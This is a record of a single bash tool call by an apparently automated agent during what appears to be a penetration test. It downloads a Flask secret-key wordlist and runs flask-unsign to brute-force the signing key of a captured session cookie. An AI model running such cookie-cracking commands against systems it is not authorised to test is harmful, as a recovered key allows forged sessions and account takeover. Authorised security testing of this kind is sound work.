# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"curl -sL --max-time 120 -o /tmp/pentest/flask_words.txt https://raw.githubusercontent.com/a0rtega/flask-unsign-wordlist/refs/heads/master/wordlist.txt\nwc -l /tmp/pentest/flask_words.txt 2\u003e/dev/null; head -3 /tmp/pentest/flask_words.txt 2\u003e/dev/null\nif [ -s /tmp/pentest/flask_words.txt ]; then flask-unsign --unsign --cookie 'eyJ1c2VyX2lkIjoxMDAzMn0.aw0fTQ.mq7GbaKMm6zmPjTu0bAf-UNIIiI' --wordlist /tmp/pentest/flask_words.txt --no-literal-eval --threads 16; fi","timeout":300},"identifier":"fetch_flask_wordlist_retry"}
```

